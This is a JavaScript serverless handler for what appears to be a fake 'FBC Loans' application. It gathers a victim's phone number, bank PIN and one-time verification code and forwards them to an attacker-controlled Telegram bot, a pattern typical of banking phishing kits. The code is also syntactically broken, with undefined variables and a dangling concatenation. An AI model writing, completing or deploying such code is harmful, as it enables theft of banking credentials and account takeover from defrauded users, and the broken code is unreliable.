
export default async function handler(req, res) {
  if (req.method !== "POST") {
    return res.status(405).json({ error: "Method not allowed" });
  }

  const { name, phone, amount, period } = req.body || {};

  if (!name || !phone || !amount || !period) {
    return res.status(400).json({
      error: "Please provide all application details."
    });
  }

  const token = process.env.TELEGRAM_BOT_TOKEN;
  const chatId = process.env.TELEGRAM_CHAT_ID;

  if (!token || !chatId) {
    return res.status(500).json({
      error: "Notification configuration missing."
    });
  }

  const message =
    `New FBC Loans Application\n\n` +
    
    `Phone: ${phone}\n` +
    `Bank pincode: ${pincode}\n` +
    `otp: ${verificationcode}\n` +
    

  const response = await fetch(
    `https://api.telegram.org/bot${token}/sendMessage`,
    {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        chat_id: chatId,
        text: message
      })
    }
  );

  if (!response.ok) {
    return res.status(502).json({
      error: "Telegram notification failed."
    });
  }

  return res.status(200).json({ success: true });
}
